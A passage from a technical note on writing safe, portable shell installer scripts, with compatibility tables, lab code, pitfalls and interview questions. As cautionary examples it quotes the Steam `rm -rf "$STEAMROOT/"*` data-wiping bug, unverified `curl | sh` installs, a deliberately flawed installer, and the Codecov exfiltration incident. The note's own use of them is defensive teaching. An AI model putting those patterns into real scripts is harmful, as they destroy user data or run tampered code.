| `cd` prints the directory when `CDPATH` supplied it | required, XCU cd (lab; measured in the matrix) | same (lab; measured in the matrix) | native non-interactive: prints nothing; `--emulate sh` sets `POSIX_CD` and prints, abbreviated to `~/...` under `$HOME` (lab; measured here, zsh manual `POSIX_CD`) | same as POSIX (lab; ksh93, mksh, and yash measured in the matrix) | same (lab; measured in the matrix) | same (lab; measured in the matrix) |
| `sh -s -- args` for `curl \| sh` | required, XCU sh | yes | yes | yes | no `-s` option: `posh: -s: unknown option` (measured in the matrix; see [[Piped-Installers]]) | yes |

| Utility | GNU coreutils | BSD and macOS | BusyBox | Note |
|---|---|---|---|---|
| `mktemp -d` with no template | default `tmp.XXXXXXXXXX` under `$TMPDIR` or `/tmp`, directories u+rwx minus umask (man page) | works as if `-t tmp` (FreeBSD man page) | `/tmp/tmp.XXXXXX` (six random characters), mode `drwx------` (BusyBox 1.37.0, measured in the matrix) | portable form is a template ending in `XXXXXX` inside the target directory (lab) |
| SHA-256 | `sha256sum` | `/sbin/sha256sum` and `/usr/bin/shasum -a 256` on macOS 27.3 (measured here) | `sha256sum` applet (`/usr/bin/sha256sum -> /bin/busybox`); no `openssl` in the Alpine or Debian image (measured in the matrix) | none are in POSIX (Utilities index); lab tries all three |
| `install` | `unlink_dest_before_opening` (install.c) | `-S` flushes to disk (FreeBSD man page) | applet with `-cdDsp`, `-o`, `-g`, `-m`, `-t` (BusyBox 1.37.0 usage text, measured in the matrix); replacing an existing file gives the path a new inode while a second hard link keeps the old content, so it does not write in place (measured in the matrix, Alpine 3.22) | not in POSIX; the lab uses `cp`, `chmod`, `mv` instead |
| `mv` onto a symlink to a directory | moves inside (POSIX; lab) | same (lab) | same (lab) | `-T` (GNU and BusyBox, "Refuse to move if DEST is a directory" in BusyBox's usage), `-h` (BSD) change it and are not POSIX (measured) |
| `sysctl -n hw.optional.arm64` | `sysctl` exists on Linux but the key does not: `cannot stat /proc/sys/hw/optional/arm64`, exit 1 (`/usr/sbin/sysctl`, Debian image, measured in the matrix) | the Rosetta probe (rustup, uv, lab) | `sysctl: error: 'hw/optional/arm64' is an unknown key`, exit 1 (Alpine image, measured in the matrix) | stubbed in the lab tests; a non-zero exit must read as "not arm64" |

## Worked example

The lab is [lab](../labs/18-installer-script-design/): `install-one.sh`, `profile-block.sh`, `detect-target.sh`, `confirm-install.sh`, and five `.bats` files.
The core of `install-one.sh` is the verify-then-publish function (verbatim from the lab file, lines 90 to 124):

```sh
do_install() {
  source_file=$1
  expected=$3
  case $source_file in
    /*) ;;
    *) fail "source must be an absolute path: $source_file" 2 ;;
  esac
  check_prefix "$2"
  case $expected in
    *[!0-9a-f]* | '') fail 'SHA256 must be 64 lowercase hex digits' 2 ;;
    *) ;;
  esac
  [ "${#expected}" -eq 64 ] || fail 'SHA256 must be 64 lowercase hex digits' 2
  [ -f "$source_file" ] || fail "source is not a regular file: $source_file" 1
  # Preflight: no side effects until the verifier is known to work.
  sha256_of /dev/null >/dev/null 2>&1 || fail 'no usable sha256 tool (need sha256sum, shasum, or openssl)' 4

  umask 077
  arm_traps
  acquire_lock
  target=$prefix/tool
  if [ -L "$target" ] || { [ -e "$target" ] && [ ! -f "$target" ]; }; then
    fail "refusing non-regular destination: $target"
  fi

  # Stage inside the prefix so the final mv is a rename(2) within one filesystem.
  stage=$(mktemp -d "$prefix/.stage.XXXXXX") || fail 'cannot create stage'
  cp "$source_file" "$stage/tool" || fail 'cannot stage file'
  # Verify the private copy, not the original path another process could swap.
  actual=$(sha256_of "$stage/tool") || fail 'cannot hash staged file'
  [ "$actual" = "$expected" ] || fail "digest mismatch: expected $expected, got $actual" 3
  chmod 0755 "$stage/tool" || fail 'cannot set mode'
  mv -f "$stage/tool" "$target" || fail 'cannot publish'
  printf 'published tool\n'
}
```

and the digest function that fails closed (verbatim, lines 29 to 42):

```sh
sha256_of() {
  if command -v sha256sum >/dev/null 2>&1; then
    out=$(sha256sum <"$1") || return 1
    printf '%s\n' "${out%% *}"
  elif command -v shasum >/dev/null 2>&1; then
    out=$(shasum -a 256 <"$1") || return 1
    printf '%s\n' "${out%% *}"
  elif command -v openssl >/dev/null 2>&1; then
    out=$(openssl dgst -sha256 <"$1") || return 1
    printf '%s\n' "${out##* }"
  else
    return 127
  fi
}
```

Captured with `sh` (macOS `/bin/sh`, bash 3.2.57 in POSIX mode) on 2026-11-28 in a scratch directory, with `payload` holding `release 2` and a newline:

```text
$ sh install-one.sh digest payload
4965430f9e0a8bcd67a6d5dff85510d4186c8b334acedf8483e7837c1d2a8cd6
$ sh install-one.sh install "$PWD/payload" "$PWD/prefix" 4965430f...8cd6
published tool                                  # exit 0, prefix/tool is -rwxr-xr-x
$ sh install-one.sh install "$PWD/payload" "$PWD/prefix" 0000...0000
install-one: digest mismatch: expected 0000...0000, got 4965430f...8cd6   # exit 3
$ mkdir prefix/.install-lock; sh install-one.sh install ...
install-one: another install holds the lock     # exit 5, the foreign lock is untouched
$ sh install-one.sh uninstall "$PWD/prefix"; sh install-one.sh uninstall "$PWD/prefix"
removed tool                                    # exit 0, both times
$ sh profile-block.sh add rc myapp '. "$HOME/.myapp/env"'; sh profile-block.sh add rc myapp '. "$HOME/.myapp/env"'
added
already present
$ sh detect-target.sh Linux aarch64; sh detect-target.sh FreeBSD amd64
aarch64-linux
detect-target: unsupported OS: FreeBSD          # exit 1
```

Run the suite with `LAB_SHELL=dash bats .` from `labs/18-installer-script-design/`; `bats .` reported `1..51` and 51 `ok` under dash 0.5.13.5 (Homebrew) on the macOS host (2026-11-28); the function-scoped `EXIT` trap test was also run alone under bash 5.3.15, zsh 5.9.2, and `zsh --emulate sh` and passed in each.
The tests are discriminating by construction: the staged-copy test replaces `cp` and fails if the script hashes the source; the no-hasher test hides every digest tool and fails if the script proceeds; the signal test has a stub `mv` kill the installer's shell and fails if the stage or lock survives; the unterminated-block test fails if `remove` deletes past the begin marker.

## Pitfalls

> [!warning] Verification that skips itself
> Trigger: `verify_checksum` returns success when the hashing tool is absent.
> Symptom: on a host without `sha256sum` the install proceeds with unverified bytes and one line of output (uv `install.sh`, `verify_checksum`, as fetched 2026-11-28).
> Fix: probe the verifier in preflight and fail closed with a distinct exit code, as the lab's exit 4 does.

> [!warning] Empty variable in a recursive delete
> Trigger: `rm -rf "$STEAMROOT/"*` with `STEAMROOT` empty.
> Symptom: the word becomes `/*`; steam-for-linux issue 3671 (2015-01-14) reports that running the script after moving the Steam directory "deleted everything on system owned by user", and commenters in the thread point to line 468, `rm -rf "$STEAMROOT/"*`, with `STEAMROOT="$(cd "${0%/*}" && echo $PWD)"` above it (attribution is the commenters', not Valve's).
> Fix: `${dir:?}` before any destructive use, refuse empty and `/`, and unlink only paths the installer recorded; the lab shows the expansion with `set --` instead of `rm`, and shows `${dir:?}` stopping the shell.

> [!warning] A second EXIT trap erases the first
> Trigger: a helper function calls `trap '...' EXIT` after the main script armed its cleanup.
> Symptom: the stage and lock are never removed, with no error (`(POSIX.1-2024 XCU 2.15 trap)`: the action "shall override a previous action").
> Fix: one cleanup function bound once, or scope helper traps in a `( )` subshell as Homebrew does; remember native zsh runs a function's `EXIT` trap at function exit.

> [!warning] A hostile file served by a trusted name
> Trigger: running a script from a host that can be modified, without a digest from another channel.
> Symptom: the Codecov uploader, altered from 2021-01-31 to 2021-04-01, posted `git remote -v` and the full environment to a third party from the CI runs that fetched the altered script during those windows.
> Fix: pin a version and a digest the caller supplies, verify before executing, and keep CI credentials out of the environment of steps that run downloaded scripts ([[Supply-Chain-Pinning-and-Verification]], [[Piped-Installers]]).

> [!warning] An error page executed as the installer
> Trigger: `curl` without `--fail` on a 404 or 5xx.
> Symptom: curl "does not consider HTTP response codes to indicate failure", exits 0, and the HTML body is written to the file and run; with `--fail` the exit status is 22 but 401 and 407 can still slip through (curl `fail.md`).
> Fix: `--fail`, download to a file, check the status, then verify the digest; a mismatch catches what the status misses.

> [!warning] Staging on the wrong filesystem
> Trigger: `mktemp -d` under `/tmp` and `mv` into `/usr/local/bin` or a home directory on another mount.
> Symptom: `mv` copies and unlinks instead of renaming, so a signal or full disk leaves a partial file at the destination (`(POSIX.1-2024 XCU mv, CONSEQUENCES OF ERRORS)`), and `rename(2)` alone would return `EXDEV`.
> Fix: stage inside the destination directory, as the lab and uv do.

> [!warning] `mv` into the wrong directory through a symlink
> Trigger: the destination path is, or becomes, a symlink to a directory.
> Symptom: `mv -f stage tool` moves the file inside the linked directory and exits 0 (the lab proves it); the new release is not at the path callers use.
> Fix: refuse a symlink or a non-regular destination before publishing, as `install-one.sh` does, and use `-T` or `-h` only behind a feature check.

> [!warning] Profile edits that duplicate, glue, or delete
> Trigger: re-running an installer; a profile whose last line has no newline; an end marker that a user deleted.
> Symptom: a second `PATH` line, a begin marker appended to the user's last line, or an unmarked `sed` range deleting everything after the begin marker.
> Fix: whole-line markers, a newline repair before appending, and a refusal when a block is unterminated (lab tests).

> [!warning] `$(cd dir && pwd)` under CDPATH
> Trigger: the caller exports `CDPATH`, and the script finds its own directory with `cd "$(dirname "$0")" && pwd`.
> Symptom: when `cd` uses a `CDPATH` entry "that pathname shall be written to the standard output" (`(POSIX.1-2024 XCU cd, STDOUT)`), so the command substitution captures the path twice, separated by a newline (lab); native non-interactive zsh prints nothing, and `zsh --emulate sh` prints a `~/...` form under `$HOME`, so the two lines need not even match (measured here, zsh 5.9.2).
> Fix: `unset CDPATH` at the top, or write `cd -- dir >/dev/null && pwd`.

> [!warning] A prompt that eats the script
> Trigger: `read` or a child that reads standard input under `curl | sh`.
> Symptom: the prompt answers itself from the next lines of the script, which never run, or the child swallows the rest of the installer.
> Fix: prompt on the terminal (`/dev/tty`), and give every other child `</dev/null`; the lab's `confirm-install.sh` and its stdin test.

## Security and robustness

- Treat the installer as code that runs with the caller's authority: no `eval` of anything derived from the environment or the network ([[eval-and-sh-c]]), no unquoted expansions, and a leading `./` or an absolute path for every file operand ([[Argument-Injection-and-Double-Dash]]; the lab rejects a relative source such as `-n`).
- Start from a known shell state: `set -u`, `umask 077` for the stage, `unset CDPATH`, and do not trust inherited `IFS` (posh imports it from the environment, measured in the matrix, so set it explicitly if you split anything).
  `ENV` and `BASH_ENV` are read by shells in some modes ([[BASH_ENV-and-ENV]]).
- Keep the trusted computing base small: verify before extracting an archive, and extract with `--no-same-owner` as uv does (`tar xf ... --no-same-owner --strip-components 1`) so an archive cannot assign ownership.
- Use unpredictable, private temporary paths: `mktemp -d` with at least six `X`, mode 0700, in the destination directory ([[Temporary-File-Attacks]]).
- Do not leave credentials or tokens in the environment the installer inherits when it runs inside CI; Codecov's exfiltration line was `env`.
- Fail loudly and early: a non-zero exit from every failing step, a distinct code for "verification failed", and no `|| true` on a step that matters.
- Test the failure paths: kill it mid-publish, hold the lock, hide the hasher, cut the file; a script whose only test is the happy path has an untested half.
- Mirror lists (uv) widen availability and widen the trust surface: every mirror must be covered by the same pinned digest, which uv's embedded values do and a digest fetched from a mirror would not.

## The principal's view

The decision is whether this software should have an installer script at all, and the answer is usually "only as a bootstrap".
The order of preference is a package from the platform's repository, then a signed static binary with a published digest that a package manager or a download-verify-run script fetches, then an installer script, and only the last needs the rest of this note.
When a script is the right delivery, keep it to what shell is good at: platform detection, a download, a verification, one publish, a profile edit.
rustup is the model: its own header says the script "just does platform detection, downloads the installer and runs it", and the logic (toolchain selection, components, updates) lives in a Rust binary with a test suite and a type system.
Uv's script is 2191 lines because it also embeds checksums, mirror lists, a receipt, and shell-specific profile logic, which is the point where the script has become a second product to maintain across `dash`, `bash` 3.2, BusyBox, and `zsh`.

The trade-offs to name when you decide:

- Atomicity ends at one file; the moment a release is a tree, you need a versioned directory and a symlink swap, and the portable `mv` cannot do that swap safely, so either require a feature-detected `mv -T` or move that step into a helper binary.
- Fail-closed verification costs support tickets (machines without a hasher, mirrors that lag a release); a skip costs a supply-chain incident.
  Decide the policy in writing and keep it in the exit-code table.
- Editing profiles is a convenience that breaks other people's dotfiles; the conservative default is to print the line and require `--modify-path`, or to write a separate file the user sources, as uv does.
- Interactive prompts are the first thing automation breaks; make `--yes` and an environment switch exist on day one, and make the default non-interactive when no terminal exists, not "yes".
- Test it like a program: run the lab's pattern (stubs on `PATH`, a missing-tool run, a signal mid-publish, a cut copy) under `dash`, `bash` 3.2, and BusyBox in CI, because the installer's users run on the shell you did not test.

Use a different tool when the installer must resolve dependencies, roll back a set, or manage many hosts: a package manager, Nix ([[Nix-Builders-and-stdenv-Phases]]), an image build, or a Python or Go program that you can type-check.

## Interview questions

> [!question] L5: Why does an installer download to a file and verify it before running, instead of piping `curl` into `sh`?
>
> > [!success]- Answer
> > A pipe runs each top-level command as soon as it parses, so a truncated or tampered download runs a prefix before anything can be checked.
> > A download to a file lets you check curl's exit status, compare a digest, and only then execute.
> > The pipe also reports only the last stage's status, so a failed `curl` can look like success (`(POSIX.1-2024 XCU 2.9.2)`).
> >
> > Follow-up: If you must support `curl | sh`, what is the minimum structure that makes a cut harmless?

> [!question] L5: What does `mv -f stage/tool "$prefix/tool"` guarantee, and what must be true for the guarantee to hold?
>
> > [!success]- Answer
> > Within one filesystem `mv` is a `rename(2)`, which atomically replaces the destination, so readers see the old file or the new one.
> > The stage must be on the destination's filesystem, because across filesystems `mv` copies and unlinks and can leave a partial file.
> > The destination must not be a symlink to a directory, or `mv` moves the file inside that directory.
> >
> > Follow-up: Why does replacing a running binary with `mv` succeed when opening it for write fails with `ETXTBSY`?

> [!question] L5: Predict the output of this script run as `sh script.sh`, one line per `echo`.
>
> ```sh
> trap 'echo A' EXIT
> trap 'echo B' EXIT
> ( trap 'echo C' EXIT )
> echo D
> ```
>
> > [!success]- Answer
> > The output is `C`, `D`, `B`, one per line.
> > The second `trap` replaces the first (`(POSIX.1-2024 XCU 2.15 trap)`), the subshell's trap runs when the subshell ends and does not touch the parent's, and `B` runs when the main shell exits.
> > Measured here under dash 0.5.13.5, bash 5.3.15, macOS bash 3.2.57, zsh 5.9.2, and macOS ksh93u+ 2012: all print `C D B`.
> > posh 0.14.1 prints only `D B`, because it never runs the EXIT trap of a subshell whose only command is `trap` (measured in the shell matrix).
> >
> > Follow-up: What changes if the second `trap` is inside a function, in bash and in native zsh?

> [!question] L6: Why must the installer verify the staged copy rather than the file it was given?
>
> > [!success]- Answer
> > The original path can be changed by another process between the check and the copy.
> > Copying into a private directory first and hashing that copy makes the verified bytes the published bytes.
> > The lab proves it by replacing `cp` with a stub that writes garbage: the install stops with exit 3, whereas a script that hashed the source would publish the garbage.
> >
> > Follow-up: The digest comes from the same server as the file. What attack does verification still not stop?

> [!question] L6: This installer is meant to download, check, and install one file. List what is wrong with it, most dangerous first.
>
> ```sh
> #!/bin/sh
> tmp=$(mktemp -d)
> curl -sL "$URL" -o "$tmp/tool"
> sha256sum -c "$SUM" || echo "bad checksum"
> mv "$tmp/tool" /usr/local/bin/tool
> rm -rf $tmp/
> ```
>
> > [!success]- Answer
> > First, nothing stops after a failed check: `|| echo` prints and continues, so the unverified file is installed; use `|| exit 3`.
> > Second, `curl -s` without `-f` writes an error page on a 404; add `--fail --show-error`, and check the status.
> > Third, `$tmp` is under `/tmp`, probably another filesystem, so `mv` copies and unlinks (partial file possible), and the file has no execute bit; stage inside `/usr/local/bin` and `chmod 0755`.
> > Fourth, no trap, so the temp directory leaks on any failure, `URL` and `SUM` are unchecked (`set -u`), and `rm -rf $tmp/` is unquoted.
> >
> > Follow-up: Which of these four would you fix first if you could fix one, and why?

> [!question] L6: How do you make a profile edit idempotent and reversible?
>
> > [!success]- Answer
> > Wrap the text in whole-line begin and end markers and add it only if the begin marker is absent, using `grep -qxF`.
> > Repair a missing final newline before appending so the marker is never glued to the user's last line.
> > Write in place (`>>`, `cat > file`) so a symlinked dotfile keeps its identity, and have `remove` refuse an unterminated block instead of deleting to end of file.
> > Better still, have the profile source a separate file the installer owns, as uv does, so later changes do not touch the user's file.
> >
> > Follow-up: What do you lose by writing in place instead of renaming over the file?

> [!question] L6: An installer must ask for confirmation but is run as `curl ... | sh`. How?
>
> > [!success]- Answer
> > Standard input is the script, so reading it would consume script text; read the controlling terminal instead.
> > Check `-t 0`; if it is false and `--yes` is absent, open `/dev/tty` for the prompt, and exit with a clear message and a distinct code when that open fails.
> > rustup does this with `< /dev/tty`, and the lab's `confirm-install.sh` reads `${INSTALL_TTY:-/dev/tty}` so a test can supply the answer.
> > Default to refusing, not accepting, when there is nowhere to ask.
> >
> > Follow-up: Why does it matter that a probe for the terminal runs in a subshell?

> [!question] L7+: Your installer publishes a release made of 40 files. How do you make the publish atomic?
>
> > [!success]- Answer
> > A single `rename(2)` is atomic for one name, so make the release one name: unpack into a new versioned directory on the same filesystem, verify it, then swing one symlink to it.
> > The swing is the hard part in portable shell: `mv new-link current` moves the link inside the directory when `current` is a symlink to a directory (POSIX `mv`), so you need `mv -T` (GNU, BusyBox) or `mv -h` (BSD), feature-detected, or a helper that calls `rename(2)`.
> > Keep the previous version until the new one has run, so rollback is another swing, and record the layout in a receipt.
> > uv's approach, a separate `mv` per file with a documented interruption window, is the non-atomic baseline.
> >
> > Follow-up: What would you test to prove a reader never sees a missing `current`?

> [!question] L7+: Design the exit-code and failure contract for an installer used by both humans and a fleet tool.
>
> > [!success]- Answer
> > Give each class of failure its own code so automation can branch without parsing text: usage, runtime failure, verification failed, missing prerequisite, concurrent run, and `128+N` for a signal.
> > Print diagnostics to standard error and a single stable result line to standard output, colour only on a terminal and not under `NO_COLOR`.
> > Make verification failures and missing hashers distinct, because the first is an incident and the second a provisioning fix.
> > Make every step idempotent so the fleet tool can retry on any non-zero code, and write a receipt so the fleet tool can read state instead of inferring it.
> > The lab's table (0 to 5, 129, 130, 143) is a concrete small version.
> >
> > Follow-up: When is it right to make "already installed" a non-zero exit?

> [!question] L7+: A security review says your installer must "verify the download". What do you ask before writing any code?
>
> > [!success]- Answer
> > Where does the digest or signature come from, and can the same attacker alter it, because a digest served beside the file proves only transport integrity.
> > Who can change the installer script itself: if it embeds the digests (uv), the trust root is the channel that delivered the script, so the script needs its own pin.
> > What happens when the verifier is missing, offline, or the file is unsigned: fail closed or skip, and who is told.
> > Whether verification covers the exact bytes that run (the staged copy), the archive contents, and any second-stage download.
> > Codecov's 2021 notice says checksum comparison could protect users, which is true only for a digest obtained out of band.
> >
> > Follow-up: How would you rotate the signing key without breaking every pinned installer in the field?

## Related

Prerequisites: [[Debian-Maintainer-Scripts]]
Next: [[Make-Recipe-Execution]], [[Homebrew-Formulas]]
See also: [[Piped-Installers]], [[Supply-Chain-Pinning-and-Verification]], [[Atomic-Writes]], [[Locking-and-Stale-Locks]], [[Cleanup-Traps-and-Re-Raising-Signals]], [[Traps-and-EXIT]], [[Idempotent-Scripts]], [[Exit-Code-Contracts]], [[Dry-Run-and-Apply]], [[Startup-File-Decision-Table]], [[PATH-Management-and-path_helper]], [[Atomic-Rename-and-fsync]], [[Safe-rm-and-Destructive-Operations]], [[Portable-sh-for-configure]], [[Autoconf-and-configure]], [[Nix-Builders-and-stdenv-Phases]], [[writeShellApplication]], [[ONESHELL-and-SHELLFLAGS]]

## Further reading

- POSIX.1-2024 XCU, Shell Command Language, 2.3, 2.8.1, 2.9.2, 2.12, and 2.15 (`set`, `trap`, `exit`): the spec for execute-as-you-parse, `-e` and `-u`, trap replacement, and trap timing.
- POSIX.1-2024 XCU `sh` (STDIN), `mv` (CONSEQUENCES OF ERRORS), `cd` (STDOUT), `command`: the read-ahead rule, the cross-filesystem partial copy, the `CDPATH` output, and `command -v`.
- rename(2) and open(2) (Linux man-pages): atomic replacement, `EXDEV`, and `ETXTBSY`.
- curl `--fail`, `--proto`, `--retry`, and `--disable` documentation: what each flag promises and where it stops.
- `rustup-init.sh`, `install.sh` of Homebrew, nvm, and uv: four real installers with four answers to truncation, verification, interaction, and profile editing.
- Debian Policy chapter 6, Package maintainer scripts and installation procedure: exit status, idempotency, and the no-terminal rule.
- Codecov, Bash Uploader Security Update (2021-04-15): the primary account of an installer-script supply-chain incident.
- steam-for-linux issue 3671 (2015): the primary report and comment thread of the empty-variable `rm -rf`.
- XDG Base Directory Specification and FHS 3.0 section 4.9: where user and local installs belong.
- zsh manual, Options, `POSIX_TRAPS`: why a function's `EXIT` trap behaves differently in native zsh.
